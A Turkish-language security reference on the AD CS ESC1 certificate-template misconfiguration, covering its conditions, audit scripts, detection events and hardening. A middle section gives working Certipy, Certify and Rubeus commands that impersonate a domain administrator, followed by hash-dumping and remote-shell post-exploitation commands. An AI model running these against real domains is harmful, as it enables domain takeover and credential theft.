# ESC1 — Yanlış Yapılandırılmış Sertifika Şablonları (Subject Alternative Name Manipülasyonu)

---

## Genel Bakış ve Teknik Mekanizma

Active Directory Certificate Services (AD CS) yapısında, bir Enterprise Certification Authority (CA) tarafından düzenlenecek sertifikaların tüm kuralları Active Directory Configuration Partition altında saklanan **sertifika şablonları (`pKICertificateTemplate`)** tarafından belirlenir:

```text
CN=Certificate Templates,CN=Public Key Services,CN=Services,CN=Configuration,DC=<domain>,DC=<tld>
```

Bir kullanıcı veya bilgisayar hesabı CA'ya bir CSR (*Certificate Signing Request*) gönderdiğinde, CA sunucusu iki temel güvenlik kararını şablon özniteliklerine göre verir:

1. **Kimlik Bilgisi Kaynağı (Subject / SAN):** Sertifikanın kimliği temsil eden `Subject` ve `Subject Alternative Name (SAN)` alanları Active Directory'deki talep eden hesaptan mı otomatik doldurulacak, yoksa talep eden istemcinin CSR içinde gönderdiği değer mi kabul edilecek?
2. **Kullanım Amacı ve Onay Süreci:** Sertifika Active Directory kimlik doğrulaması (*Kerberos PKINIT* veya *Schannel*) için geçerli bir **Extended Key Usage (EKU)** taşıyor mu ve sertifika verilmeden önce bir CA Sertifika Yöneticisinin (*Certificate Manager*) onayı gerekiyor mu?

**ESC1**, bir sertifika şablonunda **talep edenin kendi Subject/SAN değerini belirlemesine izin verilmesi** (`CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT`) ile **kimlik doğrulama EKU'su**, **geniş kayıt (enrollment) izni** ve **otomatik onay** koşullarının bir arada bulunması sonucu ortaya çıkan en yaygın AD CS yapılandırma hatasıdır.

Kerberos PKINIT (RFC 4556) veya Schannel üzerinden sertifika tabanlı kimlik doğrulama yapılırken KDC (*Key Distribution Center*), sertifikanın geçerli bir güven zincirine sahip olduğunu doğruladıktan sonra sertifikadaki `SAN` alanını (`UPN` veya `dNSName`) — ve güncel Windows sistemlerinde **KB5014754** ile gelen güçlü eşleştirme uzantısını (`szOID_NTDS_CA_SECURITY_EXT` / `1.3.6.1.4.1.311.25.2`) — Active Directory hesabıyla eşleştirir. Şablon talep edenin keyfi bir SAN sağlamasına izin veriyorsa, CA bu kimlik bilgisini kendi özel anahtarıyla imzalayarak geçerli bir kimlik doğrulama sertifikası üretmiş olur.

---

## Zafiyet Koşulları ve Kritik Bayraklar / İzinler

Bir sertifika şablonunun ESC1 açısından zafiyetli kabul edilmesi için aşağıdaki **tüm koşulların aynı anda** sağlanması gerekir:

1. **Şablonun CA Üzerinde Yayınlanmış Olması:** Şablon, en az bir Enterprise CA nesnesinin (`pKIEnrollmentService`) `certificateTemplates` özniteliğinde aktif olarak listelenmelidir.
2. **Geniş Kayıt (Enrollment) İzni:** Düşük yetkili kullanıcılar veya geniş gruplar (`Domain Users`, `Authenticated Users`, `Domain Computers`, `Everyone` vb.) şablon üzerinde **Enroll** veya **AutoEnroll** iznine sahip olmalıdır (ayrıca CA üzerinde `Enroll` iznine sahip olmalıdır).
3. **Yönetici Onayı ve Yetkili İmza Gerektirmemesi:** `msPKI-Enrollment-Flag` özniteliğinde `CT_FLAG_PEND_ALL_REQUESTS` (`0x2`) bayrağı **kapalı** olmalı ve `msPKI-RA-Signature` değeri `0` olmalıdır (veya şema sürümü 1 olmalıdır).
4. **Talep Edenin SAN Belirleyebilmesi:** `msPKI-Certificate-Name-Flag` özniteliğinde `CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT` (`0x00000001`) bayrağı **etkin** olmalıdır.
5. **Kimlik Doğrulama EKU'su İçermesi:** Şablonun `pKIExtendedKeyUsage` (ve/veya `msPKI-Certificate-Application-Policy`) özniteliği kimlik doğrulamaya izin veren bir OID içermeli ya da tamamen boş (SubCA/Any Purpose davranışı) olmalıdır.

### Kritik Öznitelikler, Bayraklar, GUID ve OID Değerleri

| Kategori | Öznitelik / Sabit | Değer / Hex / OID / GUID | Açıklama |
| :--- | :--- | :--- | :--- |
| **Subject Bayrağı** | `CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT` | `0x00000001` (`msPKI-Certificate-Name-Flag`) | Talep edenin CSR içinde kendi Subject/SAN değerini sağlamasına izin verir. |
| **SAN Bayrağı** | `CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT_ALT_NAME` | `0x00010000` (`msPKI-Certificate-Name-Flag`) | SAN değerinin talep içinde sağlanmasını belirtir (genellikle `0x1` ile birlikte değerlendirilir). |
| **Onay Bayrağı** | `CT_FLAG_PEND_ALL_REQUESTS` | `0x00000002` (`msPKI-Enrollment-Flag`) | Kapalı (`0`) olduğunda yönetici onayı olmadan otomatik sertifika düzenlenir. |
| **RA İmza Sayısı** | `msPKI-RA-Signature` | `0` | Kayıt temsilcisi (*Enrollment Agent*) imzası gerekmediğini gösterir. |
| **EKU (Client Auth)** | Client Authentication | `1.3.6.1.5.5.7.3.2` | PKINIT ve TLS istemci kimlik doğrulaması için geçerlidir. |
| **EKU (Smart Card)** | Smart Card Logon | `1.3.6.1.4.1.311.20.2.2` | Akıllı kart / PKINIT oturum açma için geçerlidir. |
| **EKU (PKINIT)** | PKINIT Client Authentication | `1.3.6.1.5.2.3.4` | Kerberos PKINIT istemci kimlik doğrulaması için geçerlidir. |
| **EKU (Any Purpose)** | Any Purpose / Boş EKU | `2.5.29.37.0` veya `null` | Tüm amaçlar (kimlik doğrulama dahil) için kullanılabilir. |
| **ACL GUID** | Certificate-Enrollment (`Enroll`) | `0e10c968-78fb-11d2-90d4-00c04f79dc55` | Şablondan sertifika talep etme genişletilmiş hakkı. |
| **ACL GUID** | Certificate-AutoEnrollment (`AutoEnroll`) | `a05b8cc2-17bc-4802-a710-e7c15ab866a2` | Otomatik sertifika kayıt genişletilmiş hakkı. |
| **SID Uzantısı** | `szOID_NTDS_CA_SECURITY_EXT` | `1.3.6.1.4.1.311.25.2` | KB5014754 ile sertifikaya gömülen Active Directory SID uzantısı. |

---

# ESC1 Koşulları
```text
CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT     -       Sertifika talep eden kullanıcı kendi SAN (Subject Alternative Name) değerini belirleyebilir
Geniş kayıt (enrollment) izni         -       Domain Users, Authenticated Users veya diğer geniş gruplar kayıt olabilir
Yönetici onayı gerekmez               -       Sertifika otomatik olarak verilir
EKU (Extended Key Usage)              -       Client Authentication, Smart Card Logon veya diğer kimlik doğrulama seçenekleri mevcuttur
```

# ESC1 Bayrakları
```text
msPKI-Certificate-Name-Flag      -      0x1 (CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT)       -       SAN değeri talep eden tarafından belirlenir
msPKI-Enrollment-Flag            -      0x0                                           -       Yönetici onayı yok
```

# ESC1 Keşif (Enumeration)
```bash
certipy-ad find -u 'test@certificate.local' -p 'sako2005!' \
    -dc-ip 192.168.0.150 \
    -ldap-scheme ldap \
    -stdout

Certify.exe find /vulnerable
Certify.exe find /vulnerable /ca:"CA-Server\CA-Name"
```

# LDAP ile ESC1 Keşfi
```bash
ldapsearch -x -H ldap://dc.domain.local \
  -D "user@domain.local" -w 'Password123' \
  -b "CN=Certificate Templates,CN=Public Key Services,CN=Services,CN=Configuration,DC=domain,DC=local" \
  "(objectClass=pKICertificateTemplate)" \
  name msPKI-Certificate-Name-Flag msPKI-Enrollment-Flag pKIExtendedKeyUsage
```

# Certipy ile ESC1 Sömürüsü
```bash
# Enumeration
certipy-ad find -u 'test@certificate.local' -p 'sako2005!' -dc-ip 192.168.0.150 -stdout

# Request Administrator TGT
certipy-ad req \
  -u 'test@certificate.local' -p 'sako2005!' \
  -dc-ip 192.168.0.150 \
  -target WIN-CERTIFICATE.certificate.local \
  -ca 'certificate-WIN-CERTIFICATE-CA' \
  -template 'VulnESC1' \
  -upn 'administrator@certificate.local'

# Authenticate
certipy-ad auth -pfx 'administrator.pfx' -dc-ip 192.168.0.150
```

# Certify ve Rubeus ile ESC1 Sömürüsü
```powershell
# Request a certificate on behalf of the Domain Admin
Certify.exe request /ca:"CA-Server\CA-Name" /template:"VulnerableTemplate" /altname:"administrator"

# Convert PEM → PFX (on Linux side)
openssl pkcs12 -in cert.pem -keyex -CSP "Microsoft Enhanced Cryptographic Provider v1.0" -export -out cert.pfx

# Buy TGT with Rubeus
Rubeus.exe asktgt /user:administrator /certificate:cert.pfx /password:'' /ptt

# Check whoami
klist
whoami /all
```

# Sömürü Sonrası (Post Exploitation)
```bash
# SMB with NT Hash
impacket-psexec -hashes ':NTHash' administrator@dc.domain.local
impacket-smbexec -hashes ':NTHash' administrator@dc.domain.local
impacket-wmiexec -hashes ':NTHash' administrator@dc.domain.local

# Secretsdump — dump all hashes
impacket-secretsdump -hashes ':NTHash' administrator@dc.domain.local

# CrackMapExec
crackmapexec smb 10.10.10.10 -u administrator -H NTHash --shares
crackmapexec smb 10.10.10.10 -u administrator -H NTHash -x "whoami"

# Evil-WinRM
evil-winrm -i 10.10.10.10 -u administrator -H NTHash
```


---

## Denetim ve Yapılandırma Kontrolü (Auditing)

### 1. PowerShell ile AD CS Şablonlarında ESC1 Denetimi

Aşağıdaki PowerShell betiği, Active Directory'de kayıtlı ve en az bir Enterprise CA üzerinde yayınlanmış sertifika şablonlarını tarayarak `CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT` (`0x1`) açık, yönetici onayı (`0x2`) kapalı, `msPKI-RA-Signature = 0` ve kimlik doğrulama EKU'suna sahip şablonları raporlar:

```powershell
# Active Directory modülü ile ESC1 adayı yayınlanmış şablonların denetimi
$configNC      = (Get-ADRootDSE).configurationNamingContext
$templatesPath = "CN=Certificate Templates,CN=Public Key Services,CN=Services,$configNC"
$enrollPath    = "CN=Enrollment Services,CN=Public Key Services,CN=Services,$configNC"

# CA'lar üzerinde aktif olarak yayınlanan tüm şablon adlarını topla
$publishedTemplates = Get-ADObject -SearchBase $enrollPath `
    -Filter { objectClass -eq "pKIEnrollmentService" } `
    -Properties certificateTemplates |
    ForEach-Object { $_.certificateTemplates } | Select-Object -Unique

$authEkus = @(
    "1.3.6.1.5.5.7.3.2",       # Client Authentication
    "1.3.6.1.4.1.311.20.2.2",  # Smart Card Logon
    "1.3.6.1.5.2.3.4",         # PKINIT Client Authentication
    "2.5.29.37.0"              # Any Purpose
)

Get-ADObject -SearchBase $templatesPath -Filter { objectClass -eq "pKICertificateTemplate" } `
    -Properties displayName, msPKI-Certificate-Name-Flag, msPKI-Enrollment-Flag, msPKI-RA-Signature, pKIExtendedKeyUsage |
    ForEach-Object {
        $nameFlag   = [int]$_.'msPKI-Certificate-Name-Flag'
        $enrollFlag = [int]$_.'msPKI-Enrollment-Flag'
        $raSig      = [int]$_.'msPKI-RA-Signature'
        $ekus       = $_.'pKIExtendedKeyUsage'

        $enrolleeSupplies = ($nameFlag -band 0x1) -ne 0
        $managerApproval  = ($enrollFlag -band 0x2) -ne 0
        $hasAuthEku       = (-not $ekus) -or (($ekus | Where-Object { $authEkus -contains $_ }).Count -gt 0)
        $isPublished      = $publishedTemplates -contains $_.Name

        if ($isPublished -and $enrolleeSupplies -and (-not $managerApproval) -and ($raSig -eq 0) -and $hasAuthEku) {
            [PSCustomObject]@{
                TemplateName    = $_.Name
                DisplayName     = $_.displayName
                PublishedOnCA   = $isPublished
                NameFlagHex     = ("0x{0:X8}" -f $nameFlag)
                EnrollFlagHex   = ("0x{0:X8}" -f $enrollFlag)
                RASignature     = $raSig
                EKUs            = if ($ekus) { $ekus -join ", " } else { "<Boş / Any>" }
            }
        }
    } | Format-Table -AutoSize
```

### 2. Şablon ACL (Enrollment İzinleri) Denetimi

Yukarıda tespit edilen bir şablon üzerinde kimlerin `Enroll` (`0e10c968-78fb-11d2-90d4-00c04f79dc55`) veya `AutoEnroll` (`a05b8cc2-17bc-4802-a710-e7c15ab866a2`) yetkisine sahip olduğunu görmek için:

```powershell
$templateName = "VulnESC1"
$configNC     = (Get-ADRootDSE).configurationNamingContext
$dn           = "AD:\CN=$templateName,CN=Certificate Templates,CN=Public Key Services,CN=Services,$configNC"

$enrollGuid     = [Guid]"0e10c968-78fb-11d2-90d4-00c04f79dc55"
$autoEnrollGuid = [Guid]"a05b8cc2-17bc-4802-a710-e7c15ab866a2"

(Get-Acl $dn).Access | Where-Object {
    $_.AccessControlType -eq "Allow" -and (
        $_.ObjectType -eq $enrollGuid -or
        $_.ObjectType -eq $autoEnrollGuid -or
        $_.ActiveDirectoryRights -match "GenericAll"
    )
} | Select-Object IdentityReference, ActiveDirectoryRights, ObjectType | Format-Table -AutoSize
```

### 3. `certutil` ve Bitwise LDAP Filtresi ile Hızlı Kontrol

```powershell
# CA üzerinde yayınlanan tüm şablonları ve temel özniteliklerini inceleme
certutil -catemplates
certutil -v -template "VulnESC1"
```

```bash
# Bitwise AND (LDAP_MATCHING_RULE_BIT_AND = 1.2.840.113556.1.4.803) ile
# CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT (0x1) etkin şablonları doğrudan filtreleme
ldapsearch -x -H ldap://dc.domain.local \
  -D "auditor@domain.local" -W \
  -b "CN=Certificate Templates,CN=Public Key Services,CN=Services,CN=Configuration,DC=domain,DC=local" \
  "(&(objectClass=pKICertificateTemplate)(msPKI-Certificate-Name-Flag:1.2.840.113556.1.4.803:=1))" \
  name displayName msPKI-Certificate-Name-Flag msPKI-Enrollment-Flag msPKI-RA-Signature pKIExtendedKeyUsage
```

---

## Risk ve Etki Analizi

ESC1, Active Directory ortamlarında **en doğrudan ve en düşük sürtünmeli Tier-0 yetki yükseltme yollarından biridir**:

- **Doğrudan Kimlik Taklidi (Impersonation):** Düşük yetkili herhangi bir etki alanı kullanıcısı, yönetici onayı gerekmeden `Domain Admin`, `Enterprise Admin` veya bir Domain Controller makine hesabı adına geçerli kimlik doğrulama sertifikası talep edebilir.
- **Parola Değişiminden Bağımsız Kalıcılık:** Düzenlenen sertifika, geçerlilik süresi boyunca (varsayılan olarak genellikle 1–2 yıl) hedef hesabın parolası değiştirilse dahi iptal (*revocation*) edilmediği sürece PKINIT/Schannel kimlik doğrulaması için geçerli kalır.
- **KB5014754 ve Güçlü Eşleştirme (Strong Mapping) Etkisi:** Mayıs 2022 güncellemesiyle (KB5014754) KDC, sertifikalarda `szOID_NTDS_CA_SECURITY_EXT` (`1.3.6.1.4.1.311.25.2`) SID uzantısını kontrol eder. Ancak `CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT` etkin olan şablonlarda CA, talep eden kullanıcının SID'sini bu uzantıya otomatik eklemez; bu nedenle `StrongCertificateBindingEnforcement = 1` (Compatibility Mode) ortamlarında yalnızca SAN UPN eşleştirmesi yeterli olmaya devam eder. `StrongCertificateBindingEnforcement = 2` (Full Enforcement) etkinleştirildiğinde ise `CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT` kullanan sertifikalar açık (explicit) `altSecurityIdentities` eşleştirmesi olmadan reddedilir. Yine de temel çözüm şablonun kendisinin sıkılaştırılmasıdır.

---

## Tespit ve İzleme (Event ID'ler ve Loglama)

ESC1 kaynaklı anomalilerin tespiti için CA sunucusunda `Audit Certification Services` (Success/Failure) ve `certutil -setreg CA\AuditFilter 127`, Domain Controller'larda ise Kerberos kimlik doğrulama denetimi etkinleştirilmelidir.

| Event ID | Kaynak / Günlük | Olay Açıklaması | ESC1 Tespitindeki Rolü |
| :---: | :--- | :--- | :--- |
| **`4886`** | Security (AD CS) | CA bir sertifika talebi aldı. | Talep eden hesap (`Requester`) ile CSR içindeki `Attributes` (`SAN` / `UPN`) uyumsuzluğunu yakalamak için temel olaydır. |
| **`4887`** | Security (AD CS) | CA bir sertifika talebini onayladı ve sertifika düzenledi. | Düzenlenen sertifikanın şablon adı, seri numarası, `Subject` ve `SAN` değerlerini kaydeder. |
| **`4888`** | Security (AD CS) | CA bir sertifika talebini reddetti. | Başarısız veya yetkisiz şablon kayıt denemelerini izler. |
| **`4898`** | Security (AD CS) | CA bir sertifika şablonu yükledi. | Yeni veya değiştirilmiş bir şablonun CA tarafından belleğe alındığını gösterir. |
| **`4899`** | Security (AD CS) | CA şablonu güncellendi. | Şablona sonradan `CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT` eklenmesi gibi yapılandırma değişimlerini izler. |
| **`4900`** | Security (AD CS) | Sertifika Hizmetleri şablon güvenliği güncellendi. | Şablon ACL'ine geniş `Enroll` izni eklenmesini tespit eder. |
| **`4768`** | Security (DC / Kerberos) | Kerberos TGT talep edildi. | Sertifika tabanlı (PKINIT) oturum açmalarda `CertIssuerName`, `CertSerialNumber`, `CertThumbprint` alanları dolar; `4887` ile korele edilir. |
| **`39` / `40` / `41`** | System (KDC — DC) | Güçlü sertifika eşleştirme (KB5014754) uyarısı veya reddi. | SID uzantısı olmayan veya zayıf eşleştirmeyle PKINIT yapmaya çalışan ESC1 sertifikalarını doğrudan işaretler. |

### SIEM Korelasyon Mantığı
- **Requester vs. SAN Uyumsuzluğu:** `Event ID 4886` ve `4887` kayıtlarında talebi gönderen kullanıcı (`Requester`) ile sertifika içindeki `UPN` / `dNSName` değerinin farklı olması (özellikle hedef UPN bir Tier-0 / ayrıcalıklı hesaba aitse) yüksek güvenilirlikli ESC1 göstergesidir.
- **CA → DC Korelasyonu:** `4887` olayında üretilen sertifikanın seri numarası (`SerialNumber`) veya parmak izi (`Thumbprint`), dakikalar içinde DC üzerinde farklı ve ayrıcalıklı bir hesap adına `Event ID 4768` oluşturuyorsa kritik alarm üretilmelidir.

---

## Sıkılaştırma ve İyileştirme (Hardening & Remediation)

1. **`CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT` Bayrağını Kaldırma (Birincil Çözüm):**
   - `certtmpl.msc` (*Certificate Templates Console*) üzerinden ilgili şablonun **Properties → Subject Name** sekmesine gidin.
   - **Supply in the request** seçeneğini kaldırıp **Build from this Active Directory information** seçeneğini etkinleştirin.
2. **CA Sertifika Yöneticisi Onayını Zorunlu Kılma:**
   - İş gereksinimi nedeniyle *Supply in the request* kesinlikle gerekliyse (ör. belirli web sunucuları), şablonun **Issuance Requirements** sekmesinde **CA certificate manager approval** (`CT_FLAG_PEND_ALL_REQUESTS` / `0x2`) seçeneğini etkinleştirin ve aynı şablonda istemci kimlik doğrulama EKU'larını (`Client Authentication`, `Smart Card Logon`, `PKINIT`) kaldırıp yalnızca `Server Authentication` (`1.3.6.1.5.5.7.3.1`) bırakın.
3. **Şablon Kayıt (Enrollment) ACL'lerini Daraltma:**
   - **Security** sekmesinden `Domain Users`, `Authenticated Users` ve `Everyone` gruplarının `Enroll` / `AutoEnroll` izinlerini kaldırın; yalnızca ilgili özel iş grubuna yetki verin.
4. **Kullanılmayan veya Zafiyetli Şablonları CA'dan Yayından Kaldırma:**
   ```powershell
   certutil -SetCATemplates -VulnESC1
   Restart-Service -Name CertSvc -Force
   ```
5. **Güçlü Sertifika Eşleştirmeyi (KB5014754) Tam Zorunlu Moda Alma:**
   - Tüm Domain Controller'larda kayıt defterinde şu değeri `2` (*Full Enforcement*) olarak yapılandırın:
     `HKLM\SYSTEM\CurrentControlSet\Services\Kdc\StrongCertificateBindingEnforcement` (`REG_DWORD` = `2`)
   - Schannel için ayrıca `HKLM\SYSTEM\CurrentControlSet\Control\SecurityProviders\Schannel\CertificateMappingMethods` değerinin güçlü eşleştirme bayraklarıyla sınırlandırılması önerilir.

---

## Özet Referans Tablosu

| Kategori | Değer / Referans |
| :--- | :--- |
| **Zafiyet Kodu** | ESC1 — Enrollee Supplies Subject + Client Auth EKU |
| **Kritik Name Flag** | `CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT` (`0x1`) |
| **Kritik Enrollment Flag** | `CT_FLAG_PEND_ALL_REQUESTS` (`0x2`) **kapalı** ve `msPKI-RA-Signature = 0` |
| **Kritik EKU OID'leri** | `1.3.6.1.5.5.7.3.2` (Client Auth), `1.3.6.1.4.1.311.20.2.2` (Smart Card), `1.3.6.1.5.2.3.4` (PKINIT), `2.5.29.37.0` / Boş |
| **Kritik ACL GUID'leri** | `0e10c968-78fb-11d2-90d4-00c04f79dc55` (Enroll), `a05b8cc2-17bc-4802-a710-e7c15ab866a2` (AutoEnroll) |
| **Temel Denetim** | Bitwise LDAP filtresi `(msPKI-Certificate-Name-Flag:1.2.840.113556.1.4.803:=1)`, `certutil -catemplates` |
| **Kritik Event ID'ler** | `4886`, `4887`, `4888`, `4898`, `4899`, `4900`, `4768`, KDC `39`/`40`/`41` |
| **Temel İyileştirme** | "Build from AD info", Yönetici Onayı (`0x2`), EKU ve ACL daraltma, `StrongCertificateBindingEnforcement = 2` |
